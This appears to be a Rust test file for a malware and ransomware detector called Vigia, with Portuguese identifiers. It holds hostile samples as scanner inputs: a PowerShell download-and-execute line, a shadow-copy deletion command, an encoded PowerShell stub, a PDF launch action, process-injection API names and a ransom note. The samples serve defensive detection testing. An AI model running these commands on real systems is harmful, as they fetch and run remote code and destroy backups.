//! O Vigia precisa ver os ataques e deixar em paz quem só está trabalhando.
use vigia::exame::{entropia, examinar, Achado, Laudo, Veredito};
use vigia::regras::{Regras, REGRAS};
use vigia::{troca_radical, Modo, Motor, Nome, Reacao, Sinal};

fn motor(modo: Modo) -> Motor<4> {
    let mut m = Motor::novo();
    m.nasceu(1, Nome::novo("Texto"), modo);
    m
}

#[test]
fn insistencia_e_encerrada_e_tropeco_e_perdoado() {
    let mut m = motor(Modo::Reagir);
    for _ in 0..4 {
        assert_eq!(m.sinal(1, Sinal::AcessoNegado, 1), Reacao::Nada);
    }
    assert_eq!(m.total(), 0);
    let reacoes: Vec<_> = (0..12).map(|_| m.sinal(1, Sinal::AcessoNegado, 2)).collect();
    assert_eq!(reacoes[10..], [Reacao::Nada, Reacao::Encerrar]);
    let i = m.morreu(1).unwrap();
    assert_eq!((m.total(), i.sinais, i.reacao, i.quem.texto()), (1, 16, Reacao::Encerrar, "Texto"));
    assert!(m.morreu(1).is_none());
}

#[test]
fn sinais_diferentes_viram_uma_historia_so() {
    let mut m = motor(Modo::Observar);
    m.sinal(1, Sinal::AcessoNegado, 5);
    m.sinal(1, Sinal::Isca, 6);
    m.sinal(1, Sinal::Queda, 7);
    assert_eq!(m.sinal(1, Sinal::Isca, 8), Reacao::Nada);
    let i = *m.incidentes().next().unwrap();
    assert_eq!((m.total(), i.sinais, i.tecnica, i.quando), (1, 4, "T1552.001", 5));
}

#[test]
fn sequestro_e_desfeito_e_edicao_nao() {
    let mut m = motor(Modo::Reagir);
    // A pessoa troca tudo na mesma folha várias vezes, ou em folhas diferentes sem pressa.
    for t in 0..20 {
        assert_eq!(m.sinal(1, Sinal::TrocaRadical(2), t), Reacao::Nada);
    }
    for g in 0..8 {
        assert_eq!(m.sinal(1, Sinal::TrocaRadical(g), 5000 + g as u64 * 700), Reacao::Nada);
    }
    assert_eq!(m.total(), 0);
    // Três folhas em menos de um segundo.
    let r: Vec<_> = (0..3).map(|g| m.sinal(1, Sinal::TrocaRadical(g), 20_000 + g as u64)).collect();
    assert_eq!(r, [Reacao::Nada, Reacao::Nada, Reacao::Desfazer]);
    assert_eq!(m.trocadas(1).collect::<Vec<_>>(), [0, 1, 2]);
    assert_eq!(m.morreu(1).unwrap().tecnica, "T1486");
}

#[test]
fn guarda_os_incidentes_mais_novos() {
    let mut m = Motor::<1>::novo();
    for i in 0..100 {
        m.avulso(Nome::novo("x"), Sinal::ArquivoPerigoso, i);
    }
    let n: Vec<_> = m.incidentes().map(|i| i.numero).collect();
    assert_eq!((n.len(), n[0], n[31]), (32, 100, 69));
}

#[test]
fn troca_radical_entende_edicao() {
    let texto = "Comprar leite, pão de queijo e um pavê para o Natal da família.".repeat(5);
    let t = texto.as_bytes();
    let cifrado: Vec<u8> = t.iter().map(|b| b ^ 0x5A).collect();
    assert!(troca_radical(t, &cifrado) && troca_radical(t, b""));
    let editado = texto.replacen("queijo", "batata", 1);
    assert!(!troca_radical(t, editado.as_bytes()));
    assert!(!troca_radical(t, &t[..t.len() / 2]));
    assert!(!troca_radical(b"curto", b"outro"));
}

#[test]
fn nome_nao_carrega_truque() {
    assert_eq!(Nome::novo("foto\u{202E}gpj.exe\n").texto(), "foto?gpj.exe?");
    assert_eq!(Nome::novo(&"ç".repeat(60)).texto().chars().count(), 24);
}

fn exame(nome: &str, dados: impl Into<Vec<u8>>) -> (Veredito, Vec<Achado>) {
    let sem = Regras::default();
    let l = examinar(nome, &mut dados.into(), sem);
    assert_eq!(Laudo::de_bytes(&l.em_bytes(), sem), Some(l));
    let achados = l.achados().collect();
    (l.veredito(sem), achados)
}

fn largo(t: &str) -> Vec<u8> {
    t.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// Monta um programa do Windows com uma seção.
fn pe(marcas: u32, conteudo: &[u8]) -> Vec<u8> {
    let mut d = vec![0; 0x400];
    d[..2].copy_from_slice(b"MZ");
    d[0x3C] = 0x80;
    d[0x80..0x84].copy_from_slice(b"PE\0\0");
    d[0x86] = 1;
    d[0x94] = 0xF0;
    let (s, n) = (0x98 + 0xF0, conteudo.len() as u32);
    for (i, v) in [(0x98 + 16, 0x1000), (s + 8, n), (s + 12, 0x1000), (s + 16, n), (s + 20, 0x400), (s + 36, marcas)] {
        d[i..i + 4].copy_from_slice(&v.to_le_bytes());
    }
    d.extend(conteudo);
    d
}

fn ruido(n: usize) -> Vec<u8> {
    let mut x = 1u64;
    let mut byte = || {
        x = x.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        (x >> 56) as u8
    };
    (0..n).map(|_| byte()).collect()
}

const CODIGO: u32 = 0x6000_0020;
const CODIGO_GRAVAVEL: u32 = 0xE000_0020;

#[test]
fn arquivos_honestos_passam() {
    for (nome, dados) in [
        ("lista.txt", b"Leite, pao e um pave. O PowerShell do trabalho travou de novo.".to_vec()),
        ("aula.pdf", b"%PDF-1.7\n1 0 obj <</Type /Catalog /OpenAction [3 0 R /Fit]>>".to_vec()),
        ("foto.jpg", [b"\xFF\xD8\xFF\xE0".to_vec(), ruido(5000)].concat()),
        ("programa.exe", pe(CODIGO, &b"codigo normal ".repeat(200))),
        ("baixa.ps1", b"$c.DownloadFile('https://exemplo.com/a.zip', 'a.zip')".to_vec()),
        ("relatorio.v2.docx", b"PK\x03\x04....[Content_Types].xml".to_vec()),
        ("vazio", vec![]),
    ] {
        assert_eq!(exame(nome, dados), (Veredito::NadaEncontrado, vec![]), "{nome}");
    }
}

#[test]
fn arquivos_perigosos_sao_pegos() {
    // Montado aqui: inteiro no código, o antivírus do Windows apagaria este teste.
    let eicar = [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
    let office = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".to_vec();
    let atalho = b"\x4C\0\0\0\x01\x14\x02\0".to_vec();
    let casos: [(&str, Vec<u8>, Achado); 13] = [
        ("eicar.com", eicar.into(), Achado::Eicar),
        ("boleto.pdf.exe", pe(CODIGO, &[0; 512]), Achado::NomeDisfarcado),
        ("fotogpj\u{202E}.scr", vec![], Achado::NomeDisfarcado),
        ("foto.jpg", pe(CODIGO, &[0; 512]), Achado::ConteudoDisfarcado),
        ("a.exe", pe(CODIGO, &ruido(4096)), Achado::Empacotado),
        ("a.ps1", largo("\u{FEFF}powershell -EncodedCommand SQBFAFgA"), Achado::ComandoEscondido),
        ("b.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://x')".to_vec(), Achado::BaixaEExecuta),
        ("c.bat", b"vssadmin delete shadows /all /quiet".to_vec(), Achado::ApagaCopias),
        ("d.pdf", b"%PDF-1.4 <</OpenAction <</S /Launch /F (cmd.exe)>>>>".to_vec(), Achado::PdfExecuta),
        ("e.doc", [office, b"AutoOpen WScript.Shell".to_vec()].concat(), Achado::MacroAutomatica),
        ("f.lnk", [atalho, largo("powershell.exe -w hidden")].concat(), Achado::AtalhoPerigoso),
        ("g.exe", pe(CODIGO_GRAVAVEL, b"VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0"), Achado::InjetaCodigo),
        ("leia.txt", b"Your files have been encrypted. Send bitcoin.".to_vec(), Achado::NotaDeResgate),
    ];
    for (nome, dados, esperado) in casos {
        let (veredito, achados) = exame(nome, dados);
        assert!(achados.contains(&esperado), "{nome}: {achados:?}");
        // Código embaralhado sozinho também existe em instaladores honestos.
        let certo = if nome == "a.exe" { Veredito::Suspeito } else { Veredito::Perigoso };
        assert_eq!(veredito, certo, "{nome}: {achados:?}");
    }
}

#[test]
fn zip_com_script_e_suspeito() {
    let zip = |nome: &str| {
        let mut z = b"PK\x03\x04PK\x01\x02".to_vec();
        z.extend([0; 24]);
        z.extend((nome.len() as u16).to_le_bytes());
        z.extend([0; 16]);
        z.extend(nome.as_bytes());
        z
    };
    assert_eq!(exame("a.zip", zip("foto.jpg")).0, Veredito::NadaEncontrado);
    assert_eq!(exame("a.zip", zip("boleto.vbs")), (Veredito::Suspeito, vec![Achado::ProgramaCompactado]));
}

#[test]
fn arquivo_torto_nao_derruba_o_exame() {
    let bom = pe(CODIGO_GRAVAVEL, &ruido(2000));
    // Corta e estraga em todos os pontos: qualquer laudo serve, desde que ele exista.
    for n in 0..1200 {
        examinar("x.exe", &mut bom[..n].to_vec(), Regras::default());
        let mut m = bom.clone();
        m[n] = 0xFF;
        examinar("x.exe", &mut m, Regras::default());
    }
    for inicio in [&b"PK\x03\x04PK\x01\x02"[..], b"MZ", b"%PDF-", b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1", b"$eicar-standard"] {
        for cauda in [vec![], vec![0xFF; 50], ruido(300)] {
            examinar("", &mut [inicio, &cauda].concat(), Regras::default());
        }
    }
}

#[test]
fn laudo_inventado_e_recusado() {
    let sem = Regras::default();
    let mut b = examinar("a", &mut b"abc".to_vec(), sem).em_bytes();
    // SHA-256 de "abc", do FIPS 180-4.
    assert_eq!(b[17..21], [0xba, 0x78, 0x16, 0xbf]);
    b[0] = 200;
    assert!(Laudo::de_bytes(&b, sem).is_none());
    b[0] = 0;
    b[8] = 0x80;
    assert!(Laudo::de_bytes(&b, sem).is_none());
    // Regra que não existe no pacote também não pode ter acusado.
    (b[8], b[9]) = (0, 1);
    assert!(Laudo::de_bytes(&b, sem).is_none());
}

#[test]
fn entropia_bate_com_a_conta() {
    assert_eq!(entropia(&[7; 100]), 0);
    assert_eq!(entropia(&[1, 2, 1, 2]), 1000);
    assert!(entropia(&ruido(65536)) > 7900);
}

const PACOTE: &str = "panthera-regras 1
versao 7
data 2027-01-10
# comentário
regra 10 T1566.001 | é o golpe do falso boleto | taxa de liberação | pague agora
regra 4 T1204.002 | usa um nome conhecido de golpe | premio.scr
";

#[test]
fn regras_do_pacote_acusam_so_com_todos_os_trechos() {
    let r = Regras::ler(PACOTE).unwrap();
    assert_eq!((r.versao, r.data, r.iter().count()), (7, "2027-01-10", 2));
    let ver = |t: &[u8]| {
        let l = examinar("a.txt", &mut t.to_vec(), r);
        assert_eq!(Laudo::de_bytes(&l.em_bytes(), r), Some(l));
        (l.veredito(r), l.acusaram(r).map(|r| r.texto).collect::<Vec<_>>())
    };
    assert_eq!(ver("Taxa de liberação".as_bytes()).0, Veredito::NadaEncontrado);
    assert_eq!(ver("PAGUE AGORA a taxa de liberação".as_bytes()), (Veredito::Perigoso, vec!["é o golpe do falso boleto"]));
    assert_eq!(ver(&largo("abra PREMIO.SCR")).0, Veredito::Suspeito);
}

#[test]
fn regras_ruins_sao_recusadas() {
    let com = |regra: &str| Regras::ler(&format!("panthera-regras 1\nversao 1\ndata 2027-01-10\n{regra}")).map(|r| r.versao);
    assert_eq!(com("regra 10 T1204 | serve de exemplo | trecho raro"), Ok(1));
    for ruim in [
        "",
        "regra 11 T1204 | peso demais | trecho raro",
        "regra 0 T1204 | peso de menos | trecho raro",
        "regra 10 X1204 | técnica errada | trecho raro",
        "regra 10 T1204 | sem trecho",
        "regra 10 T1204 | trecho curto | abc",
        "regra 10 T1204 | maiúscula nunca casa | Trecho Raro",
        "regra 10 T1204 | inventou uma linha | trecho raro\napagar tudo",
        // Acusaria qualquer programa do Windows.
        "regra 10 T1204 | acusa todo mundo | this program cannot be run",
    ] {
        assert!(com(ruim).is_err(), "{ruim}");
    }
    let uma = "regra 1 T1204 | uma entre muitas | trecho raro\n";
    assert!(com(&uma.repeat(REGRAS)).is_ok() && com(&uma.repeat(REGRAS + 1)).is_err());
    assert!(Regras::ler("").is_err() && Regras::ler(&PACOTE.replace("versao 7", "versao 0")).is_err());
}
